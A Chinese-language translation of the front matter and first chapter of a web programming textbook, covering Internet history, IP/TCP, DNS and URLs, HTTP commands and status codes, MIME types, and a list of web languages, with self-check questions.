# Web 编程：循序渐进指南








![](img/b9238616310716971170a44e5b96fc70_0_0.png)













## 献词

致我的兄弟，Dave 和 Mike。我为你们两人在生活中所取得的成就感到无比自豪，并珍惜我们年轻时共度的时光回忆。祝贺 Mike 获得计算机科学博士学位，这是他终身学习和辛勤工作的成果。特别感谢 Dave 和妻子 Aimee 为我们带来了他们美丽的女儿 Geneva。她为我们的家庭增添了新一代的生命和爱，让我们所有人更加紧密地团结在一起。
-- Marty

致我的家人和朋友，允许我从培养我们的关系中借用时间来撰写这本书。特别感谢 Martin 放弃你的空闲时间来参与这个项目；与你合作总是一种乐趣和极佳的学习经历。
-- Jessica

感谢我的家人，他们始终是善良和支持的源泉；感谢我的朋友们，容忍了我的社交疏忽；感谢 Marty 和 Jessica 让我加入他们共同制作这本书！这是一次美妙而难忘的经历。
-- Victoria

## 前言

随着网络重要性的日益增加，对精通网络的开发人员的需求也很高。计算机科学课程对这一需求反应迟缓，但许多课程现在都开设了网络编程课程。根据我们自己的经验，我们发现学习网络编程充满了其自身独特的陷阱。学生需要一本不仅介绍网络上使用的语言，还能澄清网络编程特有的难点概念、设计和调试技术以及解决常见错误的教材。

这本书之所以诞生，是因为几年前华盛顿大学的计算机科学课程中增加了一门网络编程入门课程。我们尝试使用一些现有的网络编程书籍来教授这门课程，但觉得它们不尽如人意。尽管网络具有前沿性，但许多现有的网络编程教材看起来像是多年前写的。有些书展示的示例程序只能在 Windows 上的 Microsoft Internet Explorer 浏览器中正常工作。我们还觉得其他网络教材过于侧重语言。每一章都完整地介绍一种网络语言（如 HTML 或 JavaScript），而试图这样做既不实际也不明智。最后，大多数网络书籍选择涵盖太多服务器端编程语言，并且往往对每种语言的覆盖不完整。我们对这种侧重广度而非深度的做法感到反感。

本教材侧重于大学课堂环境，并致力于成为大学生最好的教材。我们努力保持面向学生的节奏、主题顺序和写作风格。我们侧重于对每个主题进行深入且清晰的覆盖，而不是许多网络书籍中那种简略的风格。我们采用问题解决（而非语言驱动）的方法，每一章的设计都是为了让学生为新的编程作业做准备，而不仅仅是解释 HTML 和 JavaScript 等网络语言的语法细节。我们认为讨论设计、调试技术、网络编程过程中可能出现的常见错误、如何发现它们以及如何修复它们至关重要。我们还特别强调包含精心设计的教学资源，例如自检问题、示例练习和作业，以及章末案例研究。这也是一本经过大量课堂测试的教材，拥有大量支持材料库，例如家庭作业、考试、讲义、网络教程和链接。

我们还试图拥抱其他网络教材似乎缺乏的现代“Web 2.0”精神。这包括在多个章节中对 Ajax 和动态网页进行深入覆盖；严格遵守最新的 W3C 网络标准，以确保页面在所有浏览器和设备上都能正常工作；以及涵盖现代风格的真实网络应用程序的示例。我们介绍多层网络架构以及表现、逻辑和数据的分离。我们还专注于 W3C 网络标准，因此展示的所有代码和页面都将在所有网络浏览器中正确显示。

本书面向已完成现代面向对象语言（如 Java）CS1 课程的大学水平学生。除了基本的计算机编程知识外，本书将面向广泛的学生群体，无论是计算机科学专业学生还是非专业学生，都不会假设超出基本基础（循环、if/else、类型、过程、数组、对象）的长期编程经验。本书可用于类似华盛顿大学的网络开发课程，其中不到四分之一的学生将主修计算机科学或计算机工程，也可用于更高级的仅限专业学生的课程，该课程将更详细地探讨网络编程。

## 关于第二版

初版出版三年后，我们很高兴为您带来《Web 编程 逐步学习》第二版。此版本增加了几个新主题领域，并更新了大部分内容，以使其与相关网络语言和技术的现代修订保持一致。新增了三章新内容：

- 第 7 章：Web 设计。详细介绍设计和创建外观良好、吸引访问者、易于使用且易于访问的网站。

- 第 14 章：Cookie 和会话。讨论 Cookie 作为客户端和服务器之间有状态交互的载体，以及在此基础上构建的会话，以允许复杂且安全的交互，例如用户登录；将用户登录系统作为案例研究介绍。

- 第 15 章：Web 安全。久违了，我们现在介绍和讨论与编写安全网站相关的许多最重要的攻击和问题。我们将介绍攻击和漏洞，以及代码补救措施和具体示例。

我们还对现有章节和内容进行了以下主要修订和补充：

- HTML5：所有代码示例均已修改为使用网络文档语言 HTML5 版本的新功能。我们介绍了 audio、video、meter 和 datalist 等新标签，以及许多新的 HTML 表单控件和属性。在整本书中，新的 HTML5 功能都标记有 HTML5“盾牌”徽标：

- CSS3：我们现在介绍了 CSS3 样式的许多新功能，包括多列文本布局、不透明度和透明度、圆角边框、自定义字体嵌入、可缩放背景、文本转换、伪类选择器等。在整本书中，新的 CSS3 功能都标记有 CSS3“盾牌”徽标：

- JSON：除了 XML，我们现在还介绍了流行的数据交换格式。这种表达性强且简单的数据格式在网络上交换数据时变得非常流行。

- JavaScript/DOM：我们的 DOM 覆盖已更新，以包括 innerHTML 和 classlist 属性以及 document.querySelectorAll 方法等良好功能。我们还介绍了 JavaScript 中一些有用的新用法模式，例如“模块模式”。

- PDO 数据库库：第一版通过使用 mysql_* 函数演示了数据库访问，这些函数现在被认为是不良风格，因为它们仅适用于 MySQL 数据库引擎。此版本已转换为与数据库无关的 PDO 库。

- 面向对象编程：我们现在展示了在 PHP 中创建和使用对象类的基本语法，以及在 JavaScript 中创建和使用对象的语法。

- 更多 SQL：扩展了 SQL 覆盖范围，以包括 GROUP BY 和 HAVING 等子句。

- 语法参考：新增附录，包含 HTML、CSS、PHP、JavaScript、SQL 等主要函数和命令的快速参考表。

当然，文本中还进行了其他小的更改、修复和补充。随新教材内容一起提供的，是我们通常提供的在线更新课程材料，例如讲义、实验和章节讲义、家庭作业作业想法等。

总的来说，我们很高兴能为您带来这些新内容。我们意识到可能仍有您希望在这本教材中出现或希望更详细地覆盖的主题，但我们希望这个新更新的版本能解决第一版中许多最明显的遗漏和需要更新的功能。感谢您对我们这本初出茅庐的教材的反馈和支持，这使我们能为您带来这个新的和改进的版本！





## 关于作者

- Marty Stepp 是华盛顿大学的计算机科学讲师，创建了 UW 的 Web 编程课程。Marty 合著了 C#（Computing Fundamentals with C#）和 Java（Building Java Programs）的入门编程教材。Marty 还曾在 Microsoft 和 Facebook 担任 Web 开发人员。他获得了亚利桑那大学的计算机科学硕士学位。

- Jessica Miller 目前在 Microsoft Research 担任软件开发人员。此前，她曾为 Google 等公司在美国和国外开发 Web 应用程序。作为研究生，她合著了涵盖价值敏感设计、时序数据库、搜索和算法等多种主题的学术论文。Jessica 获得了亚利桑那大学的计算机科学学士学位和西班牙语文学学士学位，以及华盛顿大学的计算机科学硕士学位。

- Victoria Kirst 是 Google 的软件开发人员。此前，她为 Cisco Systems 开发过软件。她曾担任 UW 入门级 CS 课程（包括 Web 编程课）的助教和讲师，并为这些课程编写了多种 Web 应用程序。她获得了华盛顿大学的计算机科学学士/硕士学位。

## 软件和补充资源

要编写本教材中的大多数程序，只需要一个文本编辑器和 Web 浏览器。我们并不强制要求特定的编辑器，尽管作者偏爱 NotePad++ 和 TextPad（Windows）以及 TextMate（Mac）。我们通常推荐 Firefox 或 Chrome Web 浏览器，尽管任何符合标准的浏览器都可以。对于某些章节，能够访问运行 Apache 或 Microsoft IIS 等 Web 服务器软件的计算机，以及 PHP 和 MySQL 等插件，会很有帮助。

我们在网上提供了几种补充资源，例如额外练习、自检问题答案、讲义幻灯片、作业布置建议、每周实验和考试。这些资源可以在我们教材的网站上找到：

- http://www.websteppbook.com/

## 章节、单元和依赖关系

本教材的章节可以视为属于若干个“单元”的材料：

- 单元 1：使用 HTML 和 CSS 的基本客户端网页（第 1-4、7 章）
- 单元 2：使用 PHP 的服务器端 Web 编程（第 5-6、13-15 章）
- 单元 3：使用 JavaScript 的客户端 Web 编程（第 8-11 章）
- 单元 4：使用 Ajax 和 SQL 访问服务器端数据（第 12-13 章）
- 单元 5：高级主题（第 14-15 章）

第 1 章包含关于互联网和 WWW 的背景材料，教师可以将其视为选修内容。第 2-3 章（基本 HTML 和 CSS）以及第 4 章的前半部分（页面布局）基本上必须按顺序讲授。之后，读者或教师可以直接进入服务器端 PHP，或直接跳到客户端 JavaScript。JavaScript 材料使用 HTML 表单控件元素，这些内容在第 6 章（表单）开头介绍。SQL 和数据库、安全性以及 Cookie/会话可以在介绍服务器端 PHP 编程后的任何时间讲授。

下图总结了章节之间的依赖关系：

![](img/b9238616310716971170a44e5b96fc70_8_0.png)

## 章节依赖

## 致谢

Sylvia Tashkev 是华盛顿大学的前计算机科学学生，她绘制了每章标题页上所有的素描图。这些富有创意的素描图及其描绘的场景均为她的原创作品。我们感谢 Sylvia 将她非凡的才华贡献给本书。

Kevin Wallace 和 Eli White 是华盛顿大学的前计算机科学学生，他们帮助起草了第二版中两个新章节的初稿：Web 安全和 Cookie 与会话。我们感谢 Kevin 和 Eli 对此新内容的宝贵贡献。

我们要感谢在过去两年中担任我们 Web 编程课程助教的华盛顿大学本科生。他们的辛勤工作和意见帮助我们创建了每周的讲座、实验、作业、考试和其他资源。我们感谢 Will Beebe、Kasey Champion、Daniel Davenport、Morgan Doocy、Kelly Dunn、Toby Escarezo、Jason Ganzhorn、Steve Geluso、Ian Gienger、Rishi Goutam、Justin Harding、Brian Harris、Stefanie Hatcher、Sean Johnstone、Jared Jones、Craig Kochis、Kenneth Kuan、Brian Le、Amit Levy、Emma Lynch、Hélène Martin、Tanner Means、Roy McElmurray、Alex Miller、Erik Nelson、Jeff Prouty、Kaitlyn Schirmer、Anirudh Srinivas、Sylvia Tashkev、Kimberly Todd、Ryan Tucker、Trent Walkiewicz、Kevin Wallace、Eli White、Eric Wu 和 Shiny Yang。

几位曾经修读或担任过我们课程助教的华盛顿大学本科生自愿投入时间，为本教材创建了章末练习。我们感谢 Jehad Aaffneh、Will Beebe、Brad Bicknell、Young Wahn (Solomon) Choe、Jon Connolly、Kelly Dunn、Matthew Fonda、Nathan Gaither、Stefanie Hatcher、Hoon Kwon、Justin Labak、Brian Le、Michael Matthews、Brent Sandona、Soyoung Shin、Khulpat Sinteppadon、Min Sul、Sylvia Tashkev 和 Ryan Tucker。

最后，我们要感谢那些联系我们提供勘误和改进建议的学生和教师。我们感谢 Rishi Agarwal、Kenny Chou、Richard Fuhr、Tom Guo、Nadeem Abdul Hamid、Robert Jacobson、Herman Koppelman、Jeffry Lehman、Benson Limketkai、Albert Liu、Sean McGuire、Staci Menz、Kristi Nguyen、Jamie Pell、Steven Pell、Jamil Saquer、Dan Schuster、Dale Skrien、Andy Simmons、Greg Stallings 和 Sylvia Tashkev 的贡献。

# 第 1 章 因特网和万维网

![](img/b9238616310716971170a44e5b96fc70_18_0.png)

## 简介

在深入 Web 编程之前，我们将讨论因特网本身及当今使用的 Web 的性质。在进行 Web 编程时，基本了解 Web 的工作原理非常重要，这样你才能理解 Web 浏览器显示的消息、编程时遇到的错误等等。

## 章节大纲

- 1.1 什么是因特网？
- 1.1.1 历史
- 1.1.2 人物和组织
- 1.1.3 技术
- 1.2 万维网 (WWW)
- 1.2.1 客户端和服务器
- 1.2.2 URL 和 DNS
- 1.2.3 超文本传输协议 (HTTP)
- 1.2.4 Web 语言

## 1.1 什么是因特网？

> **因特网**
> 一系列全球互连的计算机网络。

因特网是一套遍及多种技术并用于个人、商业、学术和政府用途的全球计算机网络。因特网用于电子邮件、聊天、音频/视频、文件传输和网页等众多用途。

> **(万维网)** 是网页和网站的集合，代表了整个因特网的一个子集。尽管人们常将两者混淆，但万维网和因特网并不等同。

### 1.1.1 历史

因特网并非在某一时刻诞生，而是在一系列技术进步中逐渐演变而来。现代因特网的前身是一个名为 ARPANET 的美国国防部网络，它在 20 世纪 60 年代末和 70 年代用于发送电子邮件和传输文件。在 ARPANET 之前就已存在大型计算机网络，但 ARPANET 具有某些独特特征，这些特征后来证明对最终的因特网至关重要。此类特征的示例包括：

- 在计算机之间以“数据包”块的形式发送数据，
- 网络子集能够独立运行的能力，
- 动态添加和删除计算机的能力，
- 开放标准，任何人都可以创建新设备或程序来连接到它，
- 以及对网络缺乏任何集中控制。

> **协议**
> 计算机之间通信的标准格式。

网络的一个关键方面是，其计算机必须以标准方式发送和接收数据，以便能够相互理解。计算机之间信息流的这种标准也称为协议。ARPANET 在 20 世纪 70 年代继续增长，并在 20 世纪 80 年代中期开始使用许多现代因特网技术和协议。

1988 年，MCI 和其他公司获准通过因特网发送电子邮件，因特网向商业利益开放。

因特网普及率最快速的增长发生在 1991 年，当时一个名为 CERN 的欧洲科学小组提出了一个统称为万维网的新项目和一套标准。万维网在很大程度上是由英国科学家蒂姆·伯纳斯-李于 1989 年创建的。





你可以在本章参考文献部分链接的互联网协会（Internet Society）网站“互联网简史”（A Brief History of the Internet）上阅读更多有关互联网创建的内容。

## 1.1.2 人员和组织

谁在管理互联网？简单的答案是：没有人掌控整个局面：这是互联网最具吸引力的特点之一：缺乏集中控制。然而，我们确实希望互联网在一定程度上保持标准化和一致性，为此已经成立了几个组织和标准化团体来协助这一过程。

互联网工程任务组（IETF）为其协议标准制定规范，管理互联网上信息交换的方式。IETF 标准化文档通常称为请求评论（Request for Comments，简称 RFC）。互联网名称与数字地址分配机构（ICANN）控制 Web 域名和 IP 地址。万维网联盟（或 W3C）由创建最初 Web 的同一位蒂姆·伯纳斯-李（Tim Berners-Lee）领导，为各种 Web 编程语言提供 Web 标准建议，并规定网页在浏览器中应如何显示。

## 1.1.3 技术

互联网背后的一个关键思想是它分层工作。典型的互联网应用程序（如 Web 浏览器或即时通讯工具）发送的数据会经过以下硬件和软件层：

- 物理层，包括以太网电缆、光纤线路或调制解调器等设备
- 数据链路层，允许这些设备直接相互通信，例如以太网协议、无线（"wifi"）协议或 DSL 的点对点协议（PPP）
- 网络层或互联网层，由互联网协议（IP）表示
- 传输层，为网络层添加功能，例如 TCP 或 UDP
- 应用层，实现此类程序的特定通信，例如 HTTP（Web）、POP3/IMAP（电子邮件）、SSH、FTP 等。

在本节中，我们将简要介绍上述最后三层，以了解互联网通信是如何进行的。

### 互联网协议（IP）

互联网协议（简称 IP）是互联网上所有数据传输的基础通信系统。它是一种简单的协议，用于一台计算机向另一台计算机发送数据包。

任何协议的一个主要方面是寻址问题。也就是说，我如何指定要将消息发送给谁？IP 通过为互联网上的每台计算机分配一个称为 IP 地址的唯一 32 位 ID 号来处理寻址问题。对计算机而言，IP 地址只是一个大整数，但当为人们书写以供阅读时，IP 地址通常被分解为 0 到 255 之间的四个较小的整数，例如 145.10.34.3。地址的 32 位被分为 4 组，每组 8 位；8 位二进制数据可以表示 2^8 = 256 个不同的唯一整数，因此 IP 地址的每个部分都是 0 到 255 之间的数字。

IP 地址
用于在使用 IP 协议的网络中标识计算机的 32 位数字。

![](img/b9238616310716971170a44e5b96fc70_21_0.png)

您访问的每个 Web 服务器都有 IP 地址，您自己的计算机也有。您可以通过访问 whatismyip.com 等网站，或在计算机上运行 ipconfig（Windows）或 ifconfig（Mac/Linux）等程序来查找自己的 IP 地址。大多数计算机可以使用特殊 IP 地址 127.0.0.1 或使用名称 localhost 连接到自身。

通过互联网相互通信的两台计算机几乎从不直接物理连接。相反，计算机由一长串称为路由器的中间机器连接。路由器是一种接收 IP 数据包并将其转交给网络上另一台计算机的设备。路由器有多个输入和输出连接，并使用信息表来查看数据包的目标 IP 地址，从而知道将每个 IP 数据包发送到哪里。

![](img/b9238616310716971170a44e5b96fc70_21_1.png)

IP 是一种非常精简的协议；寻址和端到端路由基本上是它提供的全部功能。IP 不提供任何功能来防止以下问题：

- 数据丢失：信息在传输过程中可能会丢失。
- 损坏：信息可能以损坏或更改的状态到达。
- 重复：单条消息可能会到达两次。
- 排序：信息可能会乱序到达。（数据包 A 可能在 B 之前发送，但 B 可能在 A 之前到达目的地。）

这些问题由在 IP 之上工作的协议来处理。

### 传输控制协议（TCP）

传输控制协议（简称 TCP）是另一种在 IP 之上实现的通信标准。当一台计算机使用 IP 向另一台计算机发送数据包时，数据包到达后，用于解释和处理其数据的一组软件规则称为 TCP。

TCP
一种在计算机之间提供可靠、有序信息传输的协议。

TCP 旨在解决前面列出的 IP 的局限性。TCP 保证从一台计算机到另一台计算机的可靠、无损坏、有序传输。它通过向 IP 数据添加额外信息来实现这一点，例如有效性检查信息和每个数据包的唯一编号，以便它们在到达目的地时可以按顺序排列。使用 TCP 通信的计算机在数据到达时发送确认，并在没有收到确认时重新发送数据，以确保每个数据包都到达目的地。

TCP 还增加了多个程序和服务共享同一台物理计算机和互联网连接的能力。它通过将每个程序/服务与一个称为端口的唯一整数相关联来实现这一点。您在使用 Web 或其他支持互联网的程序时可能见过 TCP 端口。某些常见的互联网服务已被分配了标准端口，例如：

| TCP 端口 | 服务 |
| :--- | :--- |
| 21 | 文件传输（FTP） |
| 22 | 安全外壳（SSH） |
| 25, 110 | 电子邮件（SMTP, POP3） |
| 80 | Web（HTTP） |
| 443 | 安全 Web（HTTPS） |
| 993, 995 | 安全电子邮件 |

表 1.1 常用端口和服务

TCP 是互联网的一个重要层，因为它使互联网应用程序的作者无需担心底层网络的可靠性。使用 TCP 发送信息时，您可以合理地确信它将成功到达目的地。由于 TCP 始终在 IP 协议之上运行，这两者的组合通常被称为 TCP/IP。

TCP 不是唯一在 IP 之上运行的协议；其他如 UDP 协议更适合流媒体和在线游戏等其他类型的应用程序。UDP（用户数据报协议）是一种比 TCP 更简单的协议，它提供与 TCP 相同的多程序功能，但没有 TCP 的其他一些功能，例如保证消息的有序传输。UDP 对于语音和视频流量等低级网络服务的作者很有用。

## 自我检查

- 1. 互联网与万维网（WWW）有什么区别？
- 2. 互联网最重要的方面或特征有哪些？
- 3. 哪个组织决定网页和语言的标准？
- 4. 互联网协议（IP）提供哪些功能，TCP 添加了哪些额外功能？
- 5. 以下哪些是合法的 IP 地址？
  - a) www.google.com
  - b) 150.135.1.150
  - c) 123.456.789.10
  - d) 241.259.17.127
  - e) 10.0.0.1
- 6. 你的计算机的公共 IP 地址是什么？以下网站的 IP 地址是什么？
  - a) www.google.com
  - b) www.facebook.com
  - c) www.microsoft.com
  - d) www.mozilla.org

## 1.2 万维网（WWW）

万维网（简称 WWW）是一组使用名为超文本标记语言（HTML）的语言格式化的全球文档。Web 建立在 TCP/IP 之上，并添加了几种专门用于检索和查看富文本和多媒体内容的概念、语言和技术。如您所知，Web 的一个关键方面是页面通过称为超链接（或简称链接）的文本引用相互连接。

### 1.2.1 客户端和服务器

Web 由许多称为 *Web 服务器* 的计算机组成，这些计算机连接到互联网并等待连接，通常在 TCP 端口 80 上。Web 服务器可以只是一台普通计算机，也可以是一台更大、更强大的机器，具体取决于网站及其所需的流量和处理能力。

**Web 服务器**
运行软件以接受来自客户端的 Web 请求，并通过向客户端发送 Web 页面来响应的计算机。

这些服务器运行特殊的 Web 服务器软件来提供其 Web 页面。截至撰写本文时，最流行的服务器软件是 Apache Web 服务器，这是一个可以在 Windows、Linux 或 Mac 上运行的免费程序。另一个流行的服务器软件包是 Microsoft 的 Internet Information Server (IIS)，它也是免费的，但仅在 Windows 上运行。旧版 IIS 曾被认为不如 Apache，因为存在安全和性能问题，但如今两者都是成熟的 Web 服务器应用程序，为 Web 上大部分服务器提供支持。

如您所知，用户使用 *Web 浏览器* 软件连接到 Web 服务器，该软件检索并显示 Web 页面。目前，流行的 Web 浏览器包括以下内容：

- Microsoft Internet Explorer
- Mozilla Firefox
- Google Chrome
- Apple Safari
- Opera
- iPhone、Android 和 Windows Phone 等各种设备上的移动浏览器

**Web 浏览器**
用于从 Web 服务器请求和显示 Web 页面的软件。

一般来说，编写网站时，您不需要担心用户将使用什么浏览器来查看您的页面。但是，在某些情况下，不同的浏览器会以不同方式显示相同的内容，有些浏览器无法查看某些类型的内容。因此，在本教材中学习 Web 编程时，我们有时会提到可能影响您代码的浏览器之间的不兼容性和差异。

截至撰写本文时，Internet Explorer 仍然是使用最广泛的浏览器，但它是一款过时的软件，不能按照 Web 标准正确显示所有网页。IE 还有着悠久的安全问题历史，使用户暴露于病毒和其他感染之中。Firefox 和 Safari 是更现代的浏览器，能够按照标准正确显示更多网页。Opera 或许是所有浏览器中最先进的，能够正确显示即使是最复杂的网站，但在移动设备和其他利基领域之外，它的市场份额很小。





## 1.2.2 URLs and DNS

### DNS

全球范围内，人类可读名称与 Web 服务器 IP 地址之间的映射。

虽然 TCP/IP 使用的 IP 地址能够唯一标识 Internet 上的计算机，但人们不容易记住。为了解决这个问题，创建了一个称为 **域名系统（Domain Name System，DNS）** 的层。DNS 允许用户输入 Web 服务器的纯文本名称，系统会查找该 Web 服务器的 IP 地址并连接到它。

这种用于 Web 服务器的纯文本名称称为 **主机名（host name）**。（多个主机名，例如 images.google.com 和 mail.google.com，可以存在于一个总体域名中，例如 google.com。）企业和其他用户可以为自己的网站购买域名，因此 Internet 上的用户可以在浏览器中输入主机名并连接到公司的网站。一组已知的主服务器充当 **根 DNS 服务器（root DNS servers）**，为 Internet 的其余部分提供名称 / IP 地址映射。

DNS 允许用户输入 Web 服务器的纯文本名称，系统会查找该 Web 服务器的 IP 地址并连接到它。

主机名成为用户在 Web 浏览器中输入以请求特定网站或文档的较长文本字符串的一部分。这个较长的字符串称为统一资源定位符或 **URL**。URL 包含 Web 上特定文档的完整描述。例如：

```
http://www.aw-bc.com/info/regesstepp/index.html
```

协议 主机 路径

URL 以 **http**、**ftp** 或 **mailto**（电子邮件）等协议开头。URL 还包含主机名，后跟该 Web 服务器上文件或文档的路径。

许多主机名以 **www** 开头，但这仅仅是惯例，既不是必需的，也不是任何技术标准的一部分。域名末尾的后缀，例如 **.com** 或 **.org**，称为 **顶级域（top-level domain）**。顶级域大致按地理位置、组织类型和内容组织网站，例如 **.com**（商业）、** .edu**（教育）、** .gov**（政府网站）、** .fr**（法国）、** .cn**（中国）、** .au**（澳大利亚）等等。

顶级域的一个问题是 **.com** 后缀可能变得过于流行，反而适得其反。许多 Web 用户认为每个网站的名称都必须以 **.com** 结尾。这与 20 世纪 90 年代末 Web 迅速普及有关，通常被称为 **dot-com 热潮**。在热潮期间，许多网站购买了 **.com** 域名，尽管它们并非用于商业目的。大多数人正是在那时发现并开始使用 Web，因此大多数人认为 **.com** 是唯一合法的后缀。

URL 可选地包含其他信息。例如，URL 可以以 **锚点（anchor）** 结尾，指定跳转到文档中的特定位置。URL 还可以指定用于连接到服务器的 TCP 端口。（如果省略端口，浏览器使用标准 Web 端口 80。）以下 URL 演示了这些功能：

```
http://www.textpad.com/download/index.html#downloads
```

锚点

```
http://www.cs.washington.edu:8080/secret/money.txt
```

端口

URL 可能比这更复杂，包括传递称为查询字符串参数的信息，但我们将在后面的章节中讨论这一点。

## 1.2.3 超文本传输协议（HTTP）

TCP 是一种强大的协议，但万维网在 TCP 之上又添加了一层，以帮助获取和查看网页。超文本传输协议（简称 HTTP）是计算机可以发送到服务器以请求文件的一组命令。HTTP 命令包括：

- GET：从服务器请求特定文件或资源。
- POST：向服务器提交信息。
- PUT：将文件上传到服务器。
- HEAD：从服务器请求有关文件的信息，但不包括文件的全部内容。

当你在 Web 浏览器中请求页面时，浏览器会向相应的 Web 服务器发送 GET 消息。服务器返回页面，你的浏览器显示它。为了说明 Web 浏览器并没有那么神奇，我们可以从哑终端模拟 Web 浏览器的行为。如果你打开命令提示符（Windows）或终端（Mac 或 Linux），可以输入类似示例 1.1 中所示的命令来获取网页；终端提示符由 $ 表示；用户输入的命令以粗体显示。

```
$ telnet www.cs.washington.edu 80
Trying 128.208.3.88...
Connected to 128.208.3.88 (128.208.3.88).
Escape character is '^]'.
GET /index.html
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.0 ...">
<html><title>University of Washington Computer Science</title>
...
</body></html>
Connection closed by foreign host.
```

### 示例 1.1 获取网页的 Telnet 会话

第一个命令运行原始终端程序 telnet，并指示它连接到 URL www.cs.washington.edu 上 TCP 端口 80 的 Web 服务器。连接建立后，我们输入 HTTP GET 命令以检索名为 /index.html 的文档。上面的文档文本（由 ... 缩短）会发送回我们的终端，然后服务器断开与我们的连接。

HTTP 被称为无状态协议，计算机和 Web 服务器之间没有持久连接。计算机请求文档，服务器将其发送回来。如果计算机和服务器希望进行更长期的通信（例如登录电子商务网站并购买商品），这必须通过本书后面将学习的其他高级 Web 技术来模拟。

当你从 Web 服务器请求文档时，它会将该文档发送回给你（如果存在），并附带一个称为 HTTP 状态码的数字。HTTP 状态码指示你的请求是否成功。你在浏览 Web 时可能已经见过其中一些状态码。表 1.2 显示了几种常见的 HTTP 状态码。

### 表 1.2 常见 HTTP 状态码

| 代码 | 含义 |
| --- | --- |
| 200 | OK |
| 301-303 | 页面已移动（临时或永久） |
| 403 | 你被禁止访问此页面 |
| 404 | 页面未找到 |
| 500 | 服务器遇到内部错误 |

在上面的 Telnet 示例中，错误代码不会显示在屏幕上，但如果返回的错误代码不是 200（OK），你的浏览器会显示错误消息，如图 1.3 所示。

![](img/b9238616310716971170a44e5b96fc70_27_0.png)

### 图 1.3 浏览器中的 HTTP 错误 404

有些网站在 404 未找到错误上会显示精巧或有趣的错误消息，例如 homestarrunner.com。尝试访问该网站并输入一个虚假的页面 URL，看看会发生什么。

### MIME 类型

Internet 上传输的数据有多种类型，包括文本、图像、音频、视频等。许多 Web 协议使用称为 MIME 类型（或 Internet 媒体类型）的两部分标识符来对每种数据类型进行分类。每个 MIME 类型由斜杠 / 分隔的广义类型和子类型组成。例如，MIME 类型 image/jpeg 表示 JPEG 图像，通常存储在 .jpg 文件中。

表 1.3 列出了几种常见的 MIME 类型。更完整的 MIME 类型列表可以在本章的参考资料部分找到。你不需要知道 MIME 类型即可进行基本的 Web 编程，但偶尔你需要指定资源的 MIME 类型才能访问它。例如，当我们将网页链接到样式信息和脚本代码时，我们将指定 CSS 和 JavaScript 语言的 MIME 类型。

### 表 1.3 常见 MIME 类型

| MIME 类型 | 文件扩展名 | 描述 |
|---|---|---|
| application/octet-stream | .exe | 可执行程序 |
| audio/mpeg | .mp3, .mpg | MPEG 或 MP3 音乐 |
| image/gif | .gif | GIF 图像 |
| image/jpeg | .jpg | JPEG 图像 |
| image/png | .png | PNG 图像 |
| multipart/form-data | | Web 表单数据 |
| text/css | .css | 样式表 |
| text/html | .html, .htm, .php | 网页 |
| text/javascript | .js | JavaScript 程序 |
| text/plain | .txt | 纯文本数据 |
| text/xml | .xml | XML 格式数据 |
| video/quicktime | .qt, .mov | Apple QuickTime 电影 |

## 1.2.4 Web 语言

用于描述和格式化 Web 上内容的编程和文档描述语言有很多。其中包括：

- 超文本标记语言（HTML）：用于编写网页
- 层叠样式表（CSS）：为网页提供样式信息
- PHP 超文本处理器（PHP）：允许 Web 服务器动态生成页面（许多服务器端语言之一，包括 Java、Ruby on Rails、ASP.NET、Python 等）
- JavaScript（JS）：允许交互式和可编程的网页
- 可扩展标记语言（XML）：允许组织和格式化数据
- 结构化查询语言（SQL）：允许与数据库交互

本教程的其余部分将致力于在入门级别学习上述语言，以便我们可以创建丰富且交互式的网站和应用程序。

## 自我检查

- 7. 列举当今使用的三种主要 Web 浏览器和一种主要 Web 服务器程序。为什么网站设计师需要关心网站访问者使用的不同浏览器？
- 8. 从服务器 www.coralcdn.org.nvd.net 的文件夹 /bin/bookmark/ 下载文件 coralize.js 的正确 URL 是什么（端口为 8080）？
- 9. HTTP GET 请求和 POST 请求有什么区别？
- 10. HTTP 错误 403 是什么意思？为什么你可能会看到 HTTP 错误 500？





## 章节摘要

- 互联网是一个面向个人、商业、学术和政府用途的全球计算机网络集合。万维网（WWW）是互联网的一个子集，包含一组网页和网站。

- 互联网协议（IP）是用于互联网通信的一种简单底层寻址系统。互联网上的每台计算机都有一个 IP 地址。

- TCP 是构建在 IP 之上的一种协议，用于保证一台计算机到另一台计算机的可靠、有序传输。TCP 和 IP 的组合称为 TCP/IP。Web、电子邮件和文件传输等常见服务的协议构建在 TCP 之上。

- URL 是用户在 Web 浏览器中输入以请求特定网站或文档的一串文本。URL 通过名为 DNS 的服务映射到 IP 地址。

- HTTP 是 Web 的协议，构建在 TCP 之上。HTTP 允许浏览器或程序请求 Web 文档。HTTP 请求会生成网页或错误代码。

- Web 编程涉及多种语言：HTML、CSS、PHP、JavaScript、XML 和 SQL。

## 参考文献

- 互联网简史：http://www.isoc.org/internet/history/brief.shtml

- 互联网工程任务组（IETF）：http://www.ietf.org/

- IETF 请求评论（RFC）：http://www.ietf.org/rfc.html

- 互联网名称与数字地址分配机构（ICANN）：http://www.icann.org/

- 万维网联盟（W3C）：http://www.w3.org/

- HowStuffWorks：什么是 IP 地址？
  - http://computer.howstuffworks.com/question549.htm

- 我的 IP 地址是什么：http://www.whatismyip.com/

- 所有 TCP 和 UDP 端口号列表：
  - http://en.wikipedia.org/wiki/List_of_TCP_and_UDP_port_numbers

- Apache Web 服务器项目：http://www.apache.org/

- Mozilla Firefox Web 浏览器：http://www.getfirefox.com/

- Opera Web 浏览器：http://www.opera.com/

- 顶级域列表：
  - http://en.wikipedia.org/wiki/List_of_Internet_top-level_domains

- ICANN 拒绝 .xxx 顶级域提案：
  - http://news.com.com/ICANN+rejects+.xxx+domain/2100-1047_3-6071124.html

- 所有 HTTP 错误代码列表：http://en.wikipedia.org/wiki/Http_error_codes

- MIME 类型列表（按字母顺序）：
  - http://www.w3schools.com/media/media_mimeref.asp

- MIME 类型列表（按文件扩展名）：
  - http://www.webmaster-toolkit.com/mime-types.shtml

- Homestar Runner：http://www.homestarrunner.com/

# 第 2 章 HTML 基础

![](img/b9238616310716971170a44e5b96fc70_30_0.png)

## 简介

我们将通过学习编写网页的核心语言——超文本标记语言（HTML）来开始 Web 编程的学习。HTML 描述了页面的内容，例如标题、段落、图像和列表。

我们将学习的 HTML 版本是最新且最标准的版本，称为 HTML5。你编写的页面将在任何现代浏览器中运行。

本章不试图提供 HTML 标签和属性的完整列表。语言的某些方面，例如表单和表格，留给后续专注于这些元素的章节。

| Section | Title |
|---|---|
| 2.1 | 基础 HTML |
| 2.1.1 | 历史 |
| 2.1.2 | 页面结构 |
| 2.1.3 | 块级元素 |
| 2.1.4 | 内联元素 |
